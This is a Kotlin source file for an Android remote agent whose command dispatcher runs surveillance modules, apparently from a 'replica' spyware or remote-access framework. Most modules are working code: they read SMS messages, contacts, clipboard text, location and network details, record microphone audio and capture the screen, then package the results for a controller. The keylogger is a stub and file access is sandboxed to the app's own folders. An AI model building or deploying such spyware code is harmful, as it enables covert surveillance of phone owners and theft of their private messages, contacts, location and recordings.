package com.rudra.agent.modules

import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.location.Location
import android.location.LocationManager
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Process
import android.provider.ContactsContract
import androidx.core.content.ContextCompat
import com.rudra.agent.Identity
import com.rudra.agent.protocol.Protocol
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.net.NetworkInterface
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

/**
 * Capability modules. Mirrors the 18-module matrix in server/modules.py.
 * Every module returns a Result and never throws: failures are expressed
 * via status=error and a machine-readable code.
 */

class AgentContext(
    val app: Context,
    val identity: Identity,
    val startedAt: Long,
    var bootCount: Int,
) {
    var tasksDone = 0
    var tasksFailed = 0
    var lastHeartbeatMs = 0L
    var moduleCount = 0
    var window: android.view.Window? = null
    val keylogBuffer = ArrayList<String>()
    @Volatile var keylogActive = false
}

class MResult(
    val status: String,
    val code: String?,
    val meta: JSONObject,
    val data: ByteArray?,
) {
    companion object {
        fun ok(meta: JSONObject = JSONObject(), data: ByteArray? = null) = MResult(Protocol.S_OK, null, meta, data)
        fun err(code: String, meta: JSONObject = JSONObject()) = MResult(Protocol.S_ERROR, code, meta, null)
    }
}

object Modules {

    fun list(): List<String> = listOf(
        "system.info", "system.battery", "net.info", "geo.location",
        "screen.capture", "audio.record", "comm.sms", "comm.contacts",
        "clipboard.get", "fs.list", "fs.read", "proc.list",
        "keylog.start", "keylog.stop", "agent.status", "agent.selftest",
        "persist.status", "agent.reboot",
    )

    fun execute(ctx: AgentContext, module: String, params: JSONObject): MResult {
        return try {
            when (module) {
                "system.info" -> systemInfo(ctx)
                "system.battery" -> systemBattery(ctx)
                "net.info" -> netInfo(ctx)
                "geo.location" -> geoLocation(ctx)
                "screen.capture" -> screenCapture(ctx)
                "audio.record" -> audioRecord(ctx, params)
                "comm.sms" -> commSms(ctx, params)
                "comm.contacts" -> commContacts(ctx, params)
                "clipboard.get" -> clipboardGet(ctx)
                "fs.list" -> fsList(ctx, params)
                "fs.read" -> fsRead(ctx, params)
                "proc.list" -> procList(ctx)
                "keylog.start" -> keylogStart(ctx)
                "keylog.stop" -> keylogStop(ctx)
                "agent.status" -> agentStatus(ctx)
                "agent.selftest" -> agentSelftest(ctx)
                "persist.status" -> persistStatus(ctx)
                "agent.reboot" -> agentReboot(ctx)
                else -> MResult(Protocol.S_UNSUPPORTED, "unknown_module",
                    JSONObject().put("module", module), null)
            }
        } catch (e: Exception) {
            MResult.err("crash", JSONObject().put("error", e.message ?: e.javaClass.simpleName))
        }
    }

    // ---------------- system ----------------

    private fun systemInfo(ctx: AgentContext) = MResult.ok(JSONObject().apply {
        put("platform", Protocol.PLATFORM)
        put("model", Build.MODEL)
        put("manufacturer", Build.MANUFACTURER)
        put("device", Build.DEVICE)
        put("os", "android")
        put("os_version", Build.VERSION.RELEASE)
        put("sdk_int", Build.VERSION.SDK_INT)
        put("app_version", Protocol.APP_VERSION)
        put("agent_id", ctx.identity.agentId)
        put("uptime_s", round1((System.currentTimeMillis() - ctx.startedAt) / 1000.0))
        put("uid", Process.myUid())
        put("pid", Process.myPid())
    })

    private fun systemBattery(ctx: AgentContext): MResult {
        return try {
            val sticky = ctx.app.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val meta = JSONObject()
            if (sticky != null) {
                val level = sticky.getIntExtra(BatteryManager.EXTRA_LEVEL, -1)
                val scale = sticky.getIntExtra(BatteryManager.EXTRA_SCALE, -1)
                val status = sticky.getIntExtra(BatteryManager.EXTRA_STATUS, -1)
                val temp = sticky.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, -1)
                meta.put("level_pct", if (level >= 0 && scale > 0) round1(100.0 * level / scale) else null)
                meta.put("charging", status == BatteryManager.BATTERY_STATUS_CHARGING ||
                    status == BatteryManager.BATTERY_STATUS_FULL)
                meta.put("temperature_c", if (temp > 0) round1(temp / 10.0) else null)
            } else {
                meta.put("level_pct", JSONObject.NULL)
            }
            MResult.ok(meta)
        } catch (e: Exception) {
            MResult.err("no_battery", JSONObject().put("error", e.message ?: ""))
        }
    }

    // ---------------- network ----------------

    private fun netInfo(ctx: AgentContext): MResult {
        val meta = JSONObject()
        val ifaces = JSONArray()
        try {
            for (ni in NetworkInterface.getNetworkInterfaces()) {
                if (!ni.isUp || ni.isLoopback) continue
                val o = JSONObject()
                o.put("name", ni.name)
                o.put("mac", ni.hardwareAddress?.joinToString(":") { "%02x".format(it) })
                val ips = JSONArray()
                for (addr in ni.inetAddresses) ips.put(addr.hostAddress)
                o.put("ip", ips)
                ifaces.put(o)
            }
        } catch (e: Exception) {
            // best effort
        }
        meta.put("interfaces", ifaces)
        // wifi
        val wifi = JSONObject()
        try {
            @Suppress("DEPRECATION")
            val wm = ctx.app.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            @Suppress("DEPRECATION")
            val ssid = wm.connectionInfo.ssid
            wifi.put("ssid", if (ssid.isNullOrBlank() || ssid == "<unknown ssid>") null else ssid)
        } catch (e: Exception) {
            wifi.put("ssid", JSONObject.NULL)
            wifi.put("error", e.message ?: "")
        }
        meta.put("wifi", wifi)
        // connectivity
        val cm = ctx.app.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val net = cm.activeNetwork
        val caps = net?.let { cm.getNetworkCapabilities(it) }
        when {
            caps == null -> meta.put("type", "none")
            caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> meta.put("type", "wifi")
            caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> meta.put("type", "mobile")
            caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> meta.put("type", "ethernet")
            else -> meta.put("type", "other")
        }
        return MResult.ok(meta)
    }

    // ---------------- geo ----------------

    private fun geoLocation(ctx: AgentContext): MResult {
        val lm = ctx.app.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        if (ContextCompat.checkSelfPermission(ctx.app, android.Manifest.permission.ACCESS_FINE_LOCATION)
            != PackageManager.PERMISSION_GRANTED &&
            ContextCompat.checkSelfPermission(ctx.app, android.Manifest.permission.ACCESS_COARSE_LOCATION)
            != PackageManager.PERMISSION_GRANTED
        ) {
            return MResult.err("no_permission")
        }
        try {
            val providers = lm.getProviders(true)
            var best: Location? = null
            for (p in providers) {
                val loc = lm.getLastKnownLocation(p) ?: continue
                if (best == null || loc.time > best.time) best = loc
            }
            if (best == null) {
                val meta = JSONObject()
                meta.put("lat", JSONObject.NULL)
                meta.put("lon", JSONObject.NULL)
                meta.put("accuracy_m", JSONObject.NULL)
                meta.put("provider", JSONObject.NULL)
                return MResult(Protocol.S_OK, "no_fix", meta, null)
            }
            val meta = JSONObject()
            meta.put("lat", best.latitude)
            meta.put("lon", best.longitude)
            meta.put("accuracy_m", if (best.hasAccuracy()) best.accuracy else null)
            meta.put("provider", best.provider)
            meta.put("age_s", round1((System.currentTimeMillis() - best.time) / 1000.0))
            return MResult.ok(meta)
        } catch (e: Exception) {
            return MResult.err("no_fix", JSONObject().put("error", e.message ?: ""))
        }
    }

    // ---------------- screen ----------------

    private fun screenCapture(ctx: AgentContext): MResult {
        val window = ctx.window
            ?: return MResult.err("app_not_foreground",
                JSONObject().put("note", "agent window is not registered; run app in foreground"))
        val params = window.attributes
        val w = params.width
        val h = params.height
        if (w <= 0 || h <= 0) return MResult.err("no_window_size")
        if (android.os.Build.VERSION.SDK_INT < 30) {
            return MResult.err("pixel_copy_requires_api_30")
        }
        val bmp = Bitmap.createBitmap(w, h, Bitmap.Config.ARGB_8888)
        val latch = CountDownLatch(1)
        val result = arrayOfNulls<MResult>(1)
        try {
            @Suppress("DEPRECATION")
            android.view.PixelCopy.request(
                window,
                bmp,
                object : android.view.PixelCopy.OnPixelCopyFinishedListener {
                    override fun onPixelCopyFinished(resultCode: Int) {
                        if (resultCode == android.view.PixelCopy.SUCCESS) {
                            val baos = ByteArrayOutputStream()
                            bmp.compress(Bitmap.CompressFormat.PNG, 90, baos)
                            val data = baos.toByteArray()
                            result[0] = MResult.ok(JSONObject().put("format", "png")
                                .put("width", bmp.width).put("height", bmp.height)
                                .put("size", data.size), data)
                        } else {
                            result[0] = MResult.err("pixel_copy_failed_$resultCode")
                        }
                        latch.countDown()
                    }
                },
                android.os.Handler(android.os.Looper.getMainLooper()),
            )
        } catch (e: Exception) {
            return MResult.err("pixel_copy_unsupported", JSONObject().put("error", e.message ?: ""))
        }
        if (!latch.await(6, TimeUnit.SECONDS)) return MResult.err("pixel_copy_timeout")
        return result[0] ?: MResult.err("pixel_copy_no_result")
    }

    // ---------------- audio ----------------

    private fun audioRecord(ctx: AgentContext, params: JSONObject): MResult {
        if (ContextCompat.checkSelfPermission(ctx.app, android.Manifest.permission.RECORD_AUDIO)
            != PackageManager.PERMISSION_GRANTED
        ) {
            return MResult.err("no_permission")
        }
        val seconds = params.optInt("seconds", 3).coerceIn(1, 60)
        val sampleRate = 44100
        val channel = AudioFormat.CHANNEL_IN_MONO
        val format = AudioFormat.ENCODING_PCM_16BIT
        val minBuf = AudioRecord.getMinBufferSize(sampleRate, channel, format)
        if (minBuf <= 0) return MResult.err("audio_unavailable")
        val rec = AudioRecord(MediaRecorder.AudioSource.MIC, sampleRate, channel, format, minBuf * 2)
        if (rec.state != AudioRecord.STATE_INITIALIZED) {
            rec.release()
            return MResult.err("audio_init_failed")
        }
        val frame = sampleRate * seconds
        val pcm = ByteArray(frame * 2)
        rec.startRecording()
        var got = 0
        while (got < pcm.size) {
            val n = rec.read(pcm, got, pcm.size - got)
            if (n <= 0) break
            got += n
        }
        rec.stop()
        rec.release()
        val wav = toWav(pcm.copyOf(got), sampleRate, 1, 16)
        return MResult.ok(JSONObject().put("format", "wav")
            .put("seconds", round1(got / 2.0 / sampleRate))
            .put("sample_rate", sampleRate), wav)
    }

    private fun toWav(pcm: ByteArray, sampleRate: Int, channels: Int, bits: Int): ByteArray {
        val baos = ByteArrayOutputStream()
        fun w16(v: Int) { baos.write(v and 0xFF); baos.write((v shr 8) and 0xFF) }
        fun w32(v: Int) { w16(v and 0xFFFF); w16((v shr 16) and 0xFFFF) }
        baos.write("RIFF".toByteArray())
        w32(36 + pcm.size)
        baos.write("WAVE".toByteArray())
        baos.write("fmt ".toByteArray())
        w32(16)
        w16(1); w16(channels)
        w32(sampleRate)
        w32(sampleRate * channels * bits / 8)
        w16(channels * bits / 8); w16(bits)
        baos.write("data".toByteArray())
        w32(pcm.size)
        baos.write(pcm)
        return baos.toByteArray()
    }

    // ---------------- comm ----------------

    private fun commSms(ctx: AgentContext, params: JSONObject): MResult {
        if (ContextCompat.checkSelfPermission(ctx.app, android.Manifest.permission.READ_SMS)
            != PackageManager.PERMISSION_GRANTED
        ) {
            return MResult.err("no_permission")
        }
        val limit = params.optInt("limit", 20).coerceIn(1, 200)
        val out = JSONArray()
        try {
            ctx.app.contentResolver.query(android.provider.Telephony.Sms.Inbox.CONTENT_URI, null, null, null, null)
                ?.use { c ->
                    val iNum = c.getColumnIndexOrThrow("number")
                    val iBody = c.getColumnIndexOrThrow("body")
                    val iDate = c.getColumnIndexOrThrow("date")
                    val fmt = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)
                    var n = 0
                    while (c.moveToNext() && n < limit) {
                        val o = JSONObject()
                        o.put("from", c.getString(iNum))
                        o.put("body", c.getString(iBody))
                        o.put("received_at", fmt.format(Date(c.getLong(iDate))))
                        out.put(o)
                        n++
                    }
                }
        } catch (e: Exception) {
            return MResult.err("sms_query_failed", JSONObject().put("error", e.message ?: ""))
        }
        return MResult.ok(JSONObject().put("count", out.length()).put("box", "inbox").put("messages", out))
    }

    private fun commContacts(ctx: AgentContext, params: JSONObject): MResult {
        if (ContextCompat.checkSelfPermission(ctx.app, android.Manifest.permission.READ_CONTACTS)
            != PackageManager.PERMISSION_GRANTED
        ) {
            return MResult.err("no_permission")
        }
        val out = JSONArray()
        try {
            ctx.app.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER),
                null, null, null
            )?.use { c ->
                val iName = c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val iNum = c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (c.moveToNext()) {
                    out.put(JSONObject().put("name", c.getString(iName)).put("number", c.getString(iNum)))
                }
            }
        } catch (e: Exception) {
            return MResult.err("contacts_query_failed", JSONObject().put("error", e.message ?: ""))
        }
        return MResult.ok(JSONObject().put("count", out.length()).put("contacts", out))
    }

    // ---------------- clipboard ----------------

    private fun clipboardGet(ctx: AgentContext): MResult {
        return try {
            val cm = ctx.app.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val clip = cm.primaryClip
            if (clip == null || clip.itemCount == 0) {
                return MResult.ok(JSONObject().put("empty", true).put("text", JSONObject.NULL))
            }
            val text = clip.getItemAt(0).coerceToText(ctx.app).toString()
            MResult.ok(JSONObject().put("empty", false)
                .put("text", text)
                .put("length", text.length)
                .put("mime", clip.getDescription().getMimeType(0)))
        } catch (e: Exception) {
            MResult.err("clipboard_error", JSONObject().put("error", e.message ?: ""))
        }
    }

    // ---------------- filesystem (sandboxed) ----------------

    private fun fsRoots(ctx: AgentContext): List<File> {
        val roots = ArrayList<File>()
        roots.add(File(ctx.app.filesDir, ""))
        ctx.app.getExternalFilesDir(null)?.let { roots.add(it) }
        return roots.filter { it.exists() }
    }

    private fun resolveSandboxed(ctx: AgentContext, path: String): File? {
        val roots = fsRoots(ctx)
        if (roots.isEmpty()) return null
        val abs = if (path.startsWith("/")) {
            // absolute paths are interpreted relative to each sandbox root
            roots.firstOrNull { File(it, path).canonicalFile.parentFile?.startsWith(it.canonicalFile.path) != false }
                ?.let { File(it, path).canonicalFile }
        } else {
            roots.firstOrNull()?.let { File(it, path).canonicalFile }
        } ?: return null
        for (root in roots) {
            val r = root.canonicalFile
            if (abs.startsWith(r) && (abs == r || abs.path.startsWith(r.path + "/"))) return abs
        }
        return null
    }

    private fun fsList(ctx: AgentContext, params: JSONObject): MResult {
        val rel = params.optString("path", "")
        val dir = resolveSandboxed(ctx, rel) ?: return MResult.err("outside_sandbox")
        if (!dir.isDirectory) return MResult.err("not_a_directory")
        val entries = JSONArray()
        var count = 0
        dir.listFiles()?.sortedBy { it.name.lowercase() }?.forEach { f ->
            if (count >= 500) return@forEach
            val o = JSONObject()
            o.put("name", f.name)
            o.put("type", if (f.isDirectory) "dir" else "file")
            o.put("size", if (f.isFile) f.length() else 0)
            entries.put(o)
            count++
        }
        return MResult.ok(JSONObject().put("path", dir.path).put("count", count).put("entries", entries))
    }

    private fun fsRead(ctx: AgentContext, params: JSONObject): MResult {
        val rel = params.optString("path", "")
        if (rel.isBlank()) return MResult.err("missing_path")
        val file = resolveSandboxed(ctx, rel) ?: return MResult.err("outside_sandbox")
        if (!file.isFile) return MResult.err("not_a_file")
        val maxBytes = params.optLong("max_bytes", 5_242_880L).coerceAtMost(8_388_608L)
        if (file.length() > maxBytes) return MResult.err("too_large",
            JSONObject().put("size", file.length()).put("max_bytes", maxBytes))
        val data = file.readBytes()
        val mime = try {
            android.webkit.MimeTypeMap.getSingleton()
                .getMimeTypeFromExtension(file.extension.lowercase(Locale.US))
        } catch (e: Exception) { null }
        val meta = JSONObject()
        meta.put("name", file.name)
        meta.put("mime", mime ?: "application/octet-stream")
        meta.put("size", data.size.toLong())
        meta.put("path", file.path)
        return MResult.ok(meta, data)
    }

    // ---------------- processes ----------------

    private fun procList(ctx: AgentContext): MResult {
        // On Android /proc is restricted to own-process views; list what is visible.
        val out = JSONArray()
        val procDir = File("/proc")
        val pids = procDir.listFiles { f -> f.name.all { it.isDigit() } } ?: emptyArray()
        var shown = 0
        for (p in pids) {
            if (shown >= 100) break
            val o = JSONObject()
            o.put("pid", p.name)
            var name = "?"
            try {
                name = File(p, "comm").readText().trim()
            } catch (e: Exception) {
                // restricted
            }
            o.put("name", name)
            out.put(o)
            shown++
        }
        return MResult.ok(JSONObject()
            .put("count", shown)
            .put("note", "android: /proc visibility is restricted to own process in most builds"))
    }

    // ---------------- keylog (in-memory stub) ----------------

    private fun keylogStart(ctx: AgentContext): MResult {
        if (ctx.keylogActive) return MResult.ok(JSONObject().put("already_running", true))
        ctx.keylogActive = true
        return MResult.ok(JSONObject()
            .put("mode", "stub")
            .put("note", "accessibility-service stub: no keys captured in this replica build"))
    }

    private fun keylogStop(ctx: AgentContext): MResult {
        if (!ctx.keylogActive) return MResult.err("not_running")
        ctx.keylogActive = false
        val dump = JSONArray()
        synchronized(ctx.keylogBuffer) {
            dump.put(ctx.keylogBuffer)
            ctx.keylogBuffer.clear()
        }
        return MResult.ok(JSONObject().put("captured", dump.length()).put("entries", dump))
    }

    // ---------------- agent ----------------

    private fun agentStatus(ctx: AgentContext): MResult {
        val meta = JSONObject()
        meta.put("uptime_s", round1((System.currentTimeMillis() - ctx.startedAt) / 1000.0))
        meta.put("tasks_done", ctx.tasksDone)
        meta.put("tasks_failed", ctx.tasksFailed)
        meta.put("last_heartbeat_ms", ctx.lastHeartbeatMs)
        meta.put("modules", ctx.moduleCount)
        meta.put("boot_count", ctx.bootCount)
        meta.put("keylog_active", ctx.keylogActive)
        val am = ctx.app.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
        val mem = ActivityManager.MemoryInfo()
        am.getMemoryInfo(mem)
        meta.put("low_memory", mem.lowMemory)
        meta.put("total_mem_mb", mem.totalMem / (1024 * 1024))
        val procs = am.runningAppProcesses
        meta.put("running_apps", procs?.size ?: 0)
        return MResult.ok(meta)
    }

    private fun agentSelftest(ctx: AgentContext): MResult {
        fun has(perm: String) =
            ContextCompat.checkSelfPermission(ctx.app, perm) == PackageManager.PERMISSION_GRANTED
        val meta = JSONObject()
        meta.put("perm_location", has(android.Manifest.permission.ACCESS_FINE_LOCATION))
        meta.put("perm_record_audio", has(android.Manifest.permission.RECORD_AUDIO))
        meta.put("perm_read_sms", has(android.Manifest.permission.READ_SMS))
        meta.put("perm_read_contacts", has(android.Manifest.permission.READ_CONTACTS))
        meta.put("perm_post_notifications",
            if (Build.VERSION.SDK_INT >= 33) has(android.Manifest.permission.POST_NOTIFICATIONS) else true)
        val lm = ctx.app.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        meta.put("location_providers", lm.getProviders(true).size)
        meta.put("audio_min_buf", AudioRecord.getMinBufferSize(44100, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT))
        meta.put("fs_sandbox_roots", fsRoots(ctx).size)
        meta.put("sandbox_root_files", fsRoots(ctx).joinToString(",") { it.path })
        return MResult.ok(meta)
    }

    private fun persistStatus(ctx: AgentContext): MResult {
        val meta = JSONObject()
        meta.put("installed", true)
        meta.put("state_file", Identity.file(ctx.app).path)
        meta.put("boot_count", ctx.bootCount)
        meta.put("agent_id", ctx.identity.agentId)
        meta.put("label", ctx.identity.label)
        return MResult.ok(meta)
    }

    private fun agentReboot(ctx: AgentContext): MResult {
        // No-op in this replica: the service simply re-arms its reconnect loop.
        return MResult.ok(JSONObject()
            .put("action", "recorded")
            .put("note", "no-op on android; session reconnect loop remains active"))
    }

    // ---------------- helpers ----------------

    private fun round1(v: Double): Double = Math.round(v * 10.0) / 10.0
}
